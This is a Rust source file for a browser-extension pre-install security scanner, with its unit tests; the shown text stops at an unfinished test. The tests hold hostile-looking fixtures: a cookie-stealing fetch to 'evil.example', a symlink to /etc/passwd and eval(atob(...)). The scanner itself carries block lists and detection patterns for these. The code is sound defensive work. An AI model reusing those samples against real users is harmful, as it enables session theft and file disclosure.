//! Pre-install extension security scanner ("extension reviewer").
//!
//! Runs on the staged copy of an extension before anything is committed to
//! `extensions.db` or the permanent `extensions/installed` directory.
//!
//! Policy (judge verdict, option B):
//! - **Blocked** (hard-block, zero false positives): path traversal / symlink
//!   escapes, native OS binaries detected by magic bytes (ELF, PE, Mach-O) even
//!   when renamed, dangerous executable extensions, and shell scripts inside
//!   packaged `.crx` / `.xpi` archives.
//! - **Warning** (warn + explicit "Install anyway"): shell scripts in unpacked
//!   folders, broad/sensitive manifest permissions, and JS heuristics
//!   (`eval(`, `new Function(`, remote script loading, clear obfuscation,
//!   cookie exfiltration combos).
//! - `.wasm` is always allowed.

use std::collections::HashSet;
use std::fs::{self, File};
use std::io::Read;
use std::path::{Component, Path, PathBuf};

use serde::Serialize;

use crate::extensions::manifest::ExtensionManifest;

/// Files larger than this are not content-scanned for JS heuristics.
pub const MAX_JS_SCAN_BYTES: u64 = 5 * 1024 * 1024;
/// Number of `\xHH` / `\uHHHH` escapes in one file that counts as obfuscation.
pub const OBFUSCATION_ESCAPE_THRESHOLD: usize = 40;
/// Safety cap on how many entries the walker visits.
const MAX_WALK_ENTRIES: usize = 5000;
const MAX_SCAN_DEPTH: usize = 64;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ScanSeverity {
    /// Hard-block: the extension cannot be installed.
    Blocked,
    /// Warn + confirm: the user may choose "Install anyway".
    Warning,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ScanVerdict {
    Clean,
    Warning,
    Blocked,
}

impl ScanVerdict {
    pub fn as_str(self) -> &'static str {
        match self {
            ScanVerdict::Clean => "clean",
            ScanVerdict::Warning => "warning",
            ScanVerdict::Blocked => "blocked",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ScanFinding {
    pub severity: ScanSeverity,
    pub file: String,
    pub rule: String,
    pub detail: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ScanReport {
    pub verdict: ScanVerdict,
    pub findings: Vec<ScanFinding>,
    pub files_scanned: usize,
}

impl ScanReport {
    pub fn new() -> Self {
        Self {
            verdict: ScanVerdict::Clean,
            findings: Vec::new(),
            files_scanned: 0,
        }
    }

    /// Adds a finding unless the same `(file, rule)` pair is already present.
    pub fn add(&mut self, severity: ScanSeverity, file: &str, rule: &str, detail: &str) {
        if self
            .findings
            .iter()
            .any(|f| f.file == file && f.rule == rule)
        {
            return;
        }
        self.findings.push(ScanFinding {
            severity,
            file: file.to_string(),
            rule: rule.to_string(),
            detail: detail.to_string(),
        });
    }

    /// Recomputes the verdict and sorts blocked findings first.
    pub fn finish(&mut self) {
        self.findings.sort_by_key(|f| match f.severity {
            ScanSeverity::Blocked => 0,
            ScanSeverity::Warning => 1,
        });
        self.verdict = if self
            .findings
            .iter()
            .any(|f| f.severity == ScanSeverity::Blocked)
        {
            ScanVerdict::Blocked
        } else if self.findings.is_empty() {
            ScanVerdict::Clean
        } else {
            ScanVerdict::Warning
        };
    }

    /// Findings relevant to the final verdict: only blocked ones when blocked.
    pub fn display_findings(&self) -> Vec<&ScanFinding> {
        self.findings
            .iter()
            .filter(|f| self.verdict != ScanVerdict::Blocked || f.severity == ScanSeverity::Blocked)
            .collect()
    }
}

impl Default for ScanReport {
    fn default() -> Self {
        Self::new()
    }
}

/// Builds a blocked report for an archive/folder rejected during staging
/// (zip-slip `../` paths, symlink entries, backslash paths, ...).
pub fn blocked_staging_report(reason: &str) -> ScanReport {
    let mut report = ScanReport::new();
    report.add(
        ScanSeverity::Blocked,
        "(package)",
        "unsafe package path",
        reason,
    );
    report.finish();
    report
}

/// True when a staging error is a path-traversal / symlink rejection that
/// should be surfaced as a Blocked scan rather than a plain error toast.
pub fn is_unsafe_staging_error(err: &str) -> bool {
    let e = err.to_ascii_lowercase();
    [
        "traversal",
        "symlink",
        "unsafe path",
        "backslash",
        "absolute",
        "drive prefix",
        "not a normal relative path",
        "special file",
    ]
    .iter()
    .any(|k| e.contains(k))
}

const DANGEROUS_EXTENSIONS: &[&str] = &[
    "exe", "dll", "so", "dylib", "bat", "cmd", "ps1", "msi", "scr", "com", "vbs", "appimage",
    "hta", "pif", "jar", "node", "pyc", "o", "a", "psm1", "wsf", "vbe", "jse", "cpl", "ocx",
    "sys", "scf", "lnk", "reg", "ps1xml", "msh", "gadget", "wsfh", "wsh", "psc1", "msh1",
];
const SHELL_EXTENSIONS: &[&str] = &["sh", "bash", "zsh"];
const JS_EXTENSIONS: &[&str] = &["js", "mjs", "cjs", "html", "htm"];
const SENSITIVE_PERMISSIONS: &[&str] = &[
    "cookies",
    "nativemessaging",
    "debugger",
    "proxy",
    "webrequestblocking",
    "clipboardread",
];
const BROAD_HOSTS: &[&str] = &["<all_urls>", "*://*/*", "*://*", "http://*/*", "https://*/*"];

/// Scans a staged (or unpacked) extension directory.
///
/// `unpacked` is true when the user loaded an unpacked folder (shell scripts
/// are then warnings instead of blocks).
pub fn scan_extension_dir(root: &Path, unpacked: bool, manifest: &ExtensionManifest) -> ScanReport {
    let mut report = ScanReport::new();
    scan_manifest(manifest, &mut report);
    let canonical_root = root.canonicalize().unwrap_or_else(|_| root.to_path_buf());
    let mut seen = HashSet::new();
    walk(root, root, &canonical_root, unpacked, &mut report, &mut seen, 0);
    report.finish();
    report
}

fn scan_manifest(manifest: &ExtensionManifest, report: &mut ScanReport) {
    let mut perms: Vec<String> = Vec::new();
    perms.extend(manifest.permissions.iter().cloned());
    perms.extend(manifest.host_permissions.iter().cloned());
    // Unsupported / dangerous permissions are kept here (possibly prefixed).
    for p in &manifest.unsupported_permissions {
        perms.push(p.strip_prefix("optional:").unwrap_or(p).to_string());
    }
    // Optional API permissions live only in the raw manifest.
    if let Some(list) = manifest.raw.get("optional_permissions").and_then(|v| v.as_array()) {
        perms.extend(list.iter().filter_map(|v| v.as_str()).map(|s| s.to_string()));
    }
    for p in &perms {
        let t = p.trim();
        let lower = t.to_ascii_lowercase();
        if BROAD_HOSTS.contains(&lower.as_str()) {
            report.add(
                ScanSeverity::Warning,
                "manifest.json",
                &format!("broad host access {t}"),
                "can read and change data on all websites",
            );
        } else if SENSITIVE_PERMISSIONS.contains(&lower.as_str()) {
            report.add(
                ScanSeverity::Warning,
                "manifest.json",
                &format!("sensitive permission {t}"),
                "requests a sensitive browser permission",
            );
        }
    }
    for cs in &manifest.content_scripts {
        for m in &cs.matches {
            let lower = m.trim().to_ascii_lowercase();
            if BROAD_HOSTS.contains(&lower.as_str()) {
                report.add(
                    ScanSeverity::Warning,
                    "manifest.json",
                    &format!("broad host access {}", m.trim()),
                    "content script runs on all websites",
                );
            }
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn walk(
    root: &Path,
    dir: &Path,
    canonical_root: &Path,
    unpacked: bool,
    report: &mut ScanReport,
    seen: &mut HashSet<PathBuf>,
    depth: usize,
) {
    let dir_rel = dir
        .strip_prefix(root)
        .map(|p| p.to_string_lossy().replace('\\', "/"))
        .unwrap_or_default();
    let dir_label = if dir_rel.is_empty() { "(package)".to_string() } else { dir_rel };
    if depth > MAX_SCAN_DEPTH {
        report.add(
            ScanSeverity::Blocked,
            &dir_label,
            "scan incomplete",
            "folder nesting is deeper than 64 levels",
        );
        return;
    }
    if seen.len() > MAX_WALK_ENTRIES {
        report.add(
            ScanSeverity::Blocked,
            &dir_label,
            "scan incomplete",
            "extension contains more than 5000 entries",
        );
        return;
    }
    let entries = match fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(e) => {
            report.add(
                ScanSeverity::Blocked,
                &dir_label,
                "scan incomplete",
                &format!("could not read folder: {e}"),
            );
            return;
        }
    };
    let mut paths: Vec<PathBuf> = Vec::new();
    for entry in entries {
        match entry {
            Ok(entry) => paths.push(entry.path()),
            Err(e) => {
                report.add(
                    ScanSeverity::Blocked,
                    &dir_label,
                    "scan incomplete",
                    &format!("could not read folder entry: {e}"),
                );
            }
        }
    }
    paths.sort();
    for path in paths {
        if seen.len() >= MAX_WALK_ENTRIES {
            report.add(
                ScanSeverity::Blocked,
                &dir_label,
                "scan incomplete",
                "extension contains more than 5000 entries",
            );
            return;
        }
        seen.insert(path.clone());
        let rel = path
            .strip_prefix(root)
            .map(|p| p.to_string_lossy().replace('\\', "/"))
            .unwrap_or_else(|_| path.to_string_lossy().into_owned());
        if Path::new(&rel)
            .components()
            .any(|c| matches!(c, Component::ParentDir))
            || rel.split('/').any(|p| p == "..")
        {
            report.add(
                ScanSeverity::Blocked,
                &rel,
                "path traversal",
                "path contains '..'",
            );
            continue;
        }
        let meta = match fs::symlink_metadata(&path) {
            Ok(meta) => meta,
            Err(e) => {
                report.add(
                    ScanSeverity::Blocked,
                    &rel,
                    "scan incomplete",
                    &format!("could not inspect entry: {e}"),
                );
                continue;
            }
        };
        if meta.file_type().is_symlink() {
            let escapes = match path.canonicalize() {
                Ok(target) => !target.starts_with(canonical_root),
                Err(_) => true,
            };
            let link_has_parent = fs::read_link(&path)
                .map(|t| t.components().any(|c| matches!(c, Component::ParentDir)))
                .unwrap_or(false);
            if escapes || link_has_parent {
                report.add(
                    ScanSeverity::Blocked,
                    &rel,
                    "symlink escape",
                    "symlink points outside the extension folder",
                );
            } else {
                report.add(
                    ScanSeverity::Warning,
                    &rel,
                    "symlink",
                    "extension contains a symlink",
                );
            }
            continue;
        }
        if meta.is_dir() {
            walk(root, &path, canonical_root, unpacked, report, seen, depth + 1);
            continue;
        }
        if !meta.is_file() {
            report.add(
                ScanSeverity::Blocked,
                &rel,
                "special file",
                "not a regular file",
            );
            continue;
        }
        report.files_scanned += 1;
        scan_file(&path, &rel, meta.len(), unpacked, report);
    }
}

fn read_prefix(path: &Path, max: usize) -> Vec<u8> {
    let mut buf = vec![0u8; max];
    let Ok(mut f) = File::open(path) else {
        return Vec::new();
    };
    let mut filled = 0;
    while filled < max {
        match f.read(&mut buf[filled..]) {
            Ok(0) => break,
            Ok(n) => filled += n,
            Err(_) => break,
        }
    }
    buf.truncate(filled);
    buf
}

fn read_at(path: &Path, offset: u64, len: usize) -> Vec<u8> {
    use std::io::{Seek, SeekFrom};
    let Ok(mut f) = File::open(path) else {
        return Vec::new();
    };
    if f.seek(SeekFrom::Start(offset)).is_err() {
        return Vec::new();
    }
    let mut buf = vec![0u8; len];
    let mut filled = 0;
    while filled < len {
        match f.read(&mut buf[filled..]) {
            Ok(0) => break,
            Ok(n) => filled += n,
            Err(_) => break,
        }
    }
    buf.truncate(filled);
    buf
}

/// Detects native OS executable magic bytes. Returns a short label.
pub fn native_binary_kind(path: &Path, head: &[u8], size: u64) -> Option<&'static str> {
    if head.starts_with(b"\x00asm") {
        return None; // WebAssembly is allowed.
    }
    if head.starts_with(b"\x7fELF") {
        return Some("ELF executable");
    }
    if head.len() >= 4 {
        let be = u32::from_be_bytes([head[0], head[1], head[2], head[3]]);
        match be {
            0xFEED_FACE | 0xCEFA_EDFE | 0xFEED_FACF | 0xCFFA_EDFE => {
                return Some("Mach-O executable")
            }
            0xCAFE_BABE | 0xBEBA_FECA => {
                // Fat Mach-O and Java class files share 0xCAFEBABE. In a fat
                // header the next u32 is nfat_arch (small); in a class file it
                // is minor_version << 16 | major_version >= 45 (Java 1.1); real fat binaries never have 45+ slices.
                if head.len() >= 8 {
                    let n = u32::from_be_bytes([head[4], head[5], head[6], head[7]]);
                    let n = if be == 0xBEBA_FECA { n.swap_bytes() } else { n };
                    if n > 0 && n < 45 {
                        return Some("Mach-O universal binary");
                    }
                }
                return None;
            }
            _ => {}
        }
    }
    if head.starts_with(b"MZ") && head.len() >= 0x40 {
        let lfanew = u32::from_le_bytes([head[0x3c], head[0x3d], head[0x3e], head[0x3f]]) as u64;
        if lfanew >= 0x40 && lfanew.checked_add(4).is_some_and(|end| end <= size) {
            let sig = read_at(path, lfanew, 4);
            if sig == b"PE\x00\x00" {
                return Some("Windows PE executable");
            }
        }
    }
    None
}

/// Normalized lowercase file name: trailing dots and spaces removed, because
/// Windows strips them when opening a file (`x.exe.` / `x.exe ` -> `x.exe`).
fn normalized_name(rel: &str) -> String {
    let name = rel.rsplit('/').next().unwrap_or(rel);
    name.trim_end_matches(['.', ' ']).to_ascii_lowercase()
}

/// Every extension-like suffix of a file name, e.g. `libx.dylib.1` ->
/// ["dylib", "1"], `.exe` -> ["exe"], `a.tar.gz` -> ["tar", "gz"].
fn name_suffixes(name: &str) -> Vec<&str> {
    // A leading-dot name with no other dot (`.exe`) is itself an extension.
    if let Some(rest) = name.strip_prefix('.') {
        if !rest.is_empty() && !rest.contains('.') {
            return vec![rest];
        }
    }
    let trimmed = name.strip_prefix('.').unwrap_or(name);
    let parts: Vec<&str> = trimmed.split('.').collect();
    if parts.len() <= 1 {
        return Vec::new();
    }
    parts[1..].to_vec()
}

fn extension_of(rel: &str) -> String {
    let name = normalized_name(rel);
    name_suffixes(&name)
        .last()
        .map(|e| e.to_string())
        .unwrap_or_default()
}

/// True when any suffix of the (normalized) name is a dangerous extension, so
/// `libx.dylib.1`, `.exe`, `x.exe.` and `x.exe ` are all caught.
fn has_dangerous_suffix(rel: &str) -> Option<String> {
    let name = normalized_name(rel);
    let suffixes = name_suffixes(&name);
    let (last, earlier) = suffixes.split_last()?;
    // Final extension.
    if DANGEROUS_EXTENSIONS.contains(last) {
        return Some(last.to_string());
    }
    // An earlier segment only counts when every segment after it is a
    // numeric version, e.g. libx.so.1 or libx.dylib.1.2. This keeps
    // site.com.png / logo.o.png / data.a.json clean.
    for (i, s) in earlier.iter().enumerate() {
        let trailing = &suffixes[i + 1..];
        let versioned = trailing
            .iter()
            .all(|t| !t.is_empty() && t.bytes().all(|b| b.is_ascii_digit()));
        if versioned && DANGEROUS_EXTENSIONS.contains(s) {
            return Some(s.to_string());
        }
    }
    None
}

fn looks_binary(head: &[u8]) -> bool {
    head.contains(&0)
}

fn scan_file(path: &Path, rel: &str, size: u64, unpacked: bool, report: &mut ScanReport) {
    let head = read_prefix(path, 64);
    let ext = extension_of(rel);

    if let Some(kind) = native_binary_kind(path, &head, size) {
        report.add(
            ScanSeverity::Blocked,
            rel,
            "native binary",
            &format!("contains a {kind} (detected by file header)"),
        );
        return;
    }

    if head.starts_with(b"!<arch>\n") {
        report.add(
            ScanSeverity::Blocked,
            rel,
            "native binary",
            "contains a static library archive (detected by file header)",
        );
        return;
    }
    if let Some(bad) = has_dangerous_suffix(rel) {
        report.add(
            ScanSeverity::Blocked,
            rel,
            "executable file type",
            &format!(".{bad} files are not allowed in extensions"),
        );
        return;
    }
    let bin_head = head.strip_prefix(b"\xef\xbb\xbf").unwrap_or(&head);
    if ext == "bin" && (looks_binary(&head) || bin_head.starts_with(b"#!")) {
        report.add(
            ScanSeverity::Blocked,
            rel,
            "executable file type",
            ".bin file contains binary or executable content",
        );
        return;
    }

    let is_shell_ext = SHELL_EXTENSIONS.contains(&ext.as_str());
    let shebang_head = head.strip_prefix(b"\xef\xbb\xbf").unwrap_or(&head);
    let is_shebang = shebang_head.starts_with(b"#!") && ext != "wasm";
    if is_shell_ext || is_shebang {
        let what = if is_shell_ext {
            format!("shell script (.{ext})")
        } else {
            "script with a #! shebang".to_string()
        };
        if unpacked {
            report.add(
                ScanSeverity::Warning,
                rel,
                "shell script",
                &format!("{what} in an unpacked folder"),
            );
        } else {
            report.add(
                ScanSeverity::Blocked,
                rel,
                "shell script",
                &format!("{what} inside a packaged extension"),
            );
        }
        return;
    }

    if JS_EXTENSIONS.contains(&ext.as_str()) {
        if size > MAX_JS_SCAN_BYTES {
            report.add(
                ScanSeverity::Warning,
                rel,
                "file too large to scan",
                "script is larger than 5 MB and was not scanned",
            );
            return;
        }
        let Ok(bytes) = fs::read(path) else {
            return;
        };
        let text = String::from_utf8_lossy(&bytes);
        scan_js(rel, &text, &ext, report);
    }
}

fn is_ident_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'_' || c == b'$'
}

/// Finds `needle` where the match starts at a word boundary (the previous
/// byte is not an identifier character), so `retrieveEval(` is not matched.
fn contains_word(hay: &str, needle: &str) -> bool {
    let h = hay.as_bytes();
    let n = needle.as_bytes();
    if n.is_empty() || h.len() < n.len() {
        return false;
    }
    let mut i = 0;
    while i + n.len() <= h.len() {
        if &h[i..i + n.len()] == n && (i == 0 || !is_ident_char(h[i - 1])) {
            // The needle may start with a non-identifier char (e.g. "<script").
            return true;
        }
        i += 1;
    }
    false
}

fn contains_call(hay: &str, name: &str) -> bool {
    // name followed by optional whitespace and '('
    let h = hay.as_bytes();
    let n = name.as_bytes();
    let mut i = 0;
    while i + n.len() <= h.len() {
        if &h[i..i + n.len()] == n && (i == 0 || !is_ident_char(h[i - 1])) {
            let mut j = i + n.len();
            while j < h.len() && (h[j] as char).is_ascii_whitespace() {
                j += 1;
            }
            if j < h.len() && h[j] == b'(' {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn contains_new_function(hay: &str) -> bool {
    let h = hay.as_bytes();
    let mut i = 0;
    while let Some(pos) = hay[i..].find("new") {
        let start = i + pos;
        let after_new = start + 3;
        let boundary_before = start == 0 || !is_ident_char(h[start - 1]);
        if boundary_before && after_new < h.len() && (h[after_new] as char).is_ascii_whitespace() {
            let mut j = after_new;
            while j < h.len() && (h[j] as char).is_ascii_whitespace() {
                j += 1;
            }
            if hay[j..].starts_with("Function") {
                let mut k = j + "Function".len();
                let end_ok = k >= h.len() || !is_ident_char(h[k]);
                while k < h.len() && (h[k] as char).is_ascii_whitespace() {
                    k += 1;
                }
                if end_ok && k < h.len() && h[k] == b'(' {
                    return true;
                }
            }
        }
        i = start + 3;
    }
    false
}

fn count_hex_escapes(text: &str) -> usize {
    let b = text.as_bytes();
    let mut count = 0;
    let mut i = 0;
    while i + 1 < b.len() {
        if b[i] == b'\\' && (b[i + 1] == b'x' || b[i + 1] == b'u') {
            let want = if b[i + 1] == b'x' { 2 } else { 4 };
            let start = i + 2;
            if start + want <= b.len() && b[start..start + want].iter().all(|c| c.is_ascii_hexdigit())
            {
                count += 1;
                i = start + want;
                continue;
            }
        }
        i += 1;
    }
    count
}

fn has_remote_script_tag(lower: &str) -> bool {
    let mut i = 0;
    while let Some(pos) = lower[i..].find("<script") {
        let start = i + pos;
        let end = lower[start..].find('>').map(|e| start + e).unwrap_or(lower.len());
        let tag = &lower[start..end];
        if let Some(s) = tag.find("src") {
            let rest = tag[s + 3..].trim_start();
            if let Some(rest) = rest.strip_prefix('=') {
                let v = rest.trim_start().trim_start_matches(['"', '\'']).trim_start();
                if v.starts_with("http://") || v.starts_with("https://") || v.starts_with("//") {
                    return true;
                }
            }
        }
        i = start + 7;
    }
    false
}

fn scan_js(rel: &str, text: &str, ext: &str, report: &mut ScanReport) {
    let lower = text.to_ascii_lowercase();
    let has_eval = contains_call(text, "eval");
    let has_new_function = contains_new_function(text);
    let has_function_call = contains_call(text, "Function");
    let has_bracket_eval = ["['eval']", "[\"eval\"]", "[`eval`]"]
        .iter()
        .any(|k| lower.contains(k));
    if has_eval {
        report.add(
            ScanSeverity::Warning,
            rel,
            "eval()",
            "runs dynamically built code",
        );
    }
    if has_new_function || has_function_call {
        report.add(
            ScanSeverity::Warning,
            rel,
            "new Function()",
            "runs dynamically built code",
        );
    }
    if has_bracket_eval {
        report.add(
            ScanSeverity::Warning,
            rel,
            "eval()",
            "calls eval through a bracket property lookup",
        );
    }

    let dynamic_script = (lower.contains("createelement('script')")
        || lower.contains("createelement(\"script\")")
        || lower.contains("createelement(`script`)"))
        && (lower.contains("http://") || lower.contains("https://"));
    let remote_tag = matches!(ext, "html" | "htm") || lower.contains("<script");
    if (remote_tag && has_remote_script_tag(&lower)) || dynamic_script {
        report.add(
            ScanSeverity::Warning,
            rel,
            "remote script loading",
            "loads JavaScript from a remote URL",
        );
    }

    let escapes = count_hex_escapes(text);
    let atob_eval = contains_call(text, "atob") && (has_eval || contains_call(text, "Function"));
    if escapes >= OBFUSCATION_ESCAPE_THRESHOLD {
        report.add(
            ScanSeverity::Warning,
            rel,
            "obfuscated code",
            &format!("{escapes} hex/unicode escape sequences"),
        );
    } else if atob_eval {
        report.add(
            ScanSeverity::Warning,
            rel,
            "obfuscated code",
            "decodes base64 (atob) and executes it",
        );
    }

    if text.contains("document.cookie")
        && (contains_call(text, "fetch")
            || contains_word(text, "XMLHttpRequest")
            || contains_call(text, "sendBeacon"))
    {
        report.add(
            ScanSeverity::Warning,
            rel,
            "cookie access with network send",
            "reads document.cookie and sends network requests",
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::extensions::package::load_and_validate_manifest;

    fn temp_root(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "oxide-scan-{tag}-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn write_manifest(dir: &Path, extra_perms: &str) {
        fs::write(
            dir.join("manifest.json"),
            format!(
                r#"{{"manifest_version":3,"name":"Scan Test","version":"1.0","permissions":["storage"{extra_perms}]}}"#
            ),
        )
        .unwrap();
    }

    fn scan(dir: &Path, unpacked: bool) -> ScanReport {
        let manifest = load_and_validate_manifest(dir).unwrap();
        scan_extension_dir(dir, unpacked, &manifest)
    }

    fn rules(report: &ScanReport) -> Vec<(String, String)> {
        report
            .findings
            .iter()
            .map(|f| (f.file.clone(), f.rule.clone()))
            .collect()
    }

    fn pe_bytes() -> Vec<u8> {
        let mut v = vec![0u8; 0x80];
        v[0] = b'M';
        v[1] = b'Z';
        v[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
        v[0x40..0x44].copy_from_slice(b"PE\x00\x00");
        v
    }

    #[test]
    fn clean_extension_is_clean() {
        let dir = temp_root("clean");
        write_manifest(&dir, "");
        fs::write(dir.join("content.js"), "console.log('hello');").unwrap();
        fs::write(dir.join("icon.png"), [0x89, b'P', b'N', b'G', 0, 0, 0, 0]).unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        assert!(r.files_scanned >= 3);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn renamed_elf_is_blocked() {
        let dir = temp_root("elf");
        write_manifest(&dir, "");
        fs::write(dir.join("icon.png"), b"\x7fELF\x02\x01\x01\x00rest").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Blocked);
        assert!(rules(&r).contains(&("icon.png".into(), "native binary".into())));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn renamed_pe_is_blocked_but_mz_text_is_not() {
        let dir = temp_root("pe");
        write_manifest(&dir, "");
        fs::write(dir.join("logo.jpg"), pe_bytes()).unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Blocked);
        assert!(rules(&r).contains(&("logo.jpg".into(), "native binary".into())));
        fs::remove_file(dir.join("logo.jpg")).unwrap();
        fs::write(
            dir.join("notes.txt"),
            "MZ is a band from the 90s, and this text file is definitely not a PE executable at all.",
        )
        .unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn renamed_macho_is_blocked_and_java_class_is_not() {
        let dir = temp_root("macho");
        write_manifest(&dir, "");
        fs::write(dir.join("a.dat"), [0xCF, 0xFA, 0xED, 0xFE, 0, 0, 0, 0]).unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Blocked);
        fs::remove_file(dir.join("a.dat")).unwrap();
        // Fat Mach-O with 2 archs.
        fs::write(dir.join("fat.dat"), [0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 2]).unwrap();
        assert_eq!(scan(&dir, false).verdict, ScanVerdict::Blocked);
        fs::remove_file(dir.join("fat.dat")).unwrap();
        // Java class file: minor 0, major 52.
        fs::write(dir.join("Thing.class"), [0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 52]).unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn wasm_is_allowed() {
        let dir = temp_root("wasm");
        write_manifest(&dir, "");
        fs::write(dir.join("mod.wasm"), b"\x00asm\x01\x00\x00\x00").unwrap();
        fs::write(dir.join("mod2.wasm"), b"\x00asm\x01\x00\x00\x00").unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn dangerous_extensions_are_blocked() {
        for name in ["setup.exe", "lib.dll", "run.bat", "x.ps1", "go.vbs", "a.AppImage"] {
            let dir = temp_root("ext");
            write_manifest(&dir, "");
            fs::write(dir.join(name), "plain text").unwrap();
            let r = scan(&dir, true);
            assert_eq!(r.verdict, ScanVerdict::Blocked, "{name}");
            let _ = fs::remove_dir_all(&dir);
        }
        let dir = temp_root("so");
        write_manifest(&dir, "");
        fs::write(dir.join("libfoo.so.1"), "text").unwrap();
        assert_eq!(scan(&dir, true).verdict, ScanVerdict::Blocked);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn shell_scripts_block_packaged_and_warn_unpacked() {
        let dir = temp_root("sh");
        write_manifest(&dir, "");
        fs::write(dir.join("build.sh"), "echo hi\n").unwrap();
        let packaged = scan(&dir, false);
        assert_eq!(packaged.verdict, ScanVerdict::Blocked);
        assert!(rules(&packaged).contains(&("build.sh".into(), "shell script".into())));
        let unpacked = scan(&dir, true);
        assert_eq!(unpacked.verdict, ScanVerdict::Warning);
        fs::remove_file(dir.join("build.sh")).unwrap();
        fs::write(dir.join("tool"), "#!/usr/bin/env python\nprint(1)\n").unwrap();
        assert_eq!(scan(&dir, false).verdict, ScanVerdict::Blocked);
        assert_eq!(scan(&dir, true).verdict, ScanVerdict::Warning);
        let _ = fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn symlink_escape_is_blocked() {
        let dir = temp_root("sym");
        write_manifest(&dir, "");
        std::os::unix::fs::symlink("/etc/passwd", dir.join("leak.txt")).unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Blocked);
        assert!(rules(&r).contains(&("leak.txt".into(), "symlink escape".into())));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn eval_new_function_remote_script_and_all_urls_warn() {
        let dir = temp_root("js");
        write_manifest(&dir, r#", "<all_urls>", "cookies""#);
        fs::write(dir.join("background.js"), "const x = eval('1+1');").unwrap();
        fs::write(dir.join("gen.js"), "const f = new Function('return 2');").unwrap();
        fs::write(
            dir.join("popup.html"),
            r#"<html><script src="https://cdn.example.com/x.js"><\/script></html>"#,
        )
        .unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Warning, "{:?}", r.findings);
        let rs = rules(&r);
        assert!(rs.contains(&("background.js".into(), "eval()".into())), "{rs:?}");
        assert!(rs.contains(&("gen.js".into(), "new Function()".into())), "{rs:?}");
        assert!(rs.contains(&("popup.html".into(), "remote script loading".into())), "{rs:?}");
        assert!(
            rs.contains(&("manifest.json".into(), "broad host access <all_urls>".into())),
            "{rs:?}"
        );
        assert!(
            rs.contains(&("manifest.json".into(), "sensitive permission cookies".into())),
            "{rs:?}"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn eval_word_boundary_and_minified_js_are_clean() {
        let dir = temp_root("min");
        write_manifest(&dir, "");
        fs::write(
            dir.join("a.js"),
            "function retrieveEval(x){return medieval(x)}retrieveEval(1);",
        )
        .unwrap();
        let mut minified = String::from("(function(e,t){");
        for i in 0..400 {
            minified.push_str(&format!("var a{i}=e[{i}]||t.{i};"));
        }
        minified.push_str("})(window,document);");
        fs::write(dir.join("bundle.min.js"), minified).unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn obfuscation_and_cookie_exfil_warn() {
        let dir = temp_root("obf");
        write_manifest(&dir, "");
        let blob: String = (0..45).map(|_| "\\x41").collect();
        fs::write(dir.join("obf.js"), format!("var s=\"{blob}\";")).unwrap();
        fs::write(dir.join("b64.js"), "eval(atob('YWxlcnQoMSk='));").unwrap();
        fs::write(
            dir.join("cookie.js"),
            "const c = document.cookie; fetch('https://evil.example/?c=' + c);",
        )
        .unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Warning);
        let rs = rules(&r);
        assert!(rs.contains(&("obf.js".into(), "obfuscated code".into())), "{rs:?}");
        assert!(rs.contains(&("b64.js".into(), "obfuscated code".into())), "{rs:?}");
        assert!(
            rs.contains(&("cookie.js".into(), "cookie access with network send".into())),
            "{rs:?}"
        );
        // One finding per (file, rule).
        let mut uniq = rs.clone();
        uniq.sort();
        uniq.dedup();
        assert_eq!(uniq.len(), rs.len());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn blocked_wins_over_warning_and_display_hides_warnings() {
        let dir = temp_root("mix");
        write_manifest(&dir, r#", "<all_urls>""#);
        fs::write(dir.join("icon.png"), b"\x7fELF\x02\x01\x01\x00").unwrap();
        let r = scan(&dir, false);
        assert_eq!(r.verdict, ScanVerdict::Blocked);
        assert!(r.findings.len() >= 2);
        assert!(r
            .display_findings()
            .iter()
            .all(|f| f.severity == ScanSeverity::Blocked));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
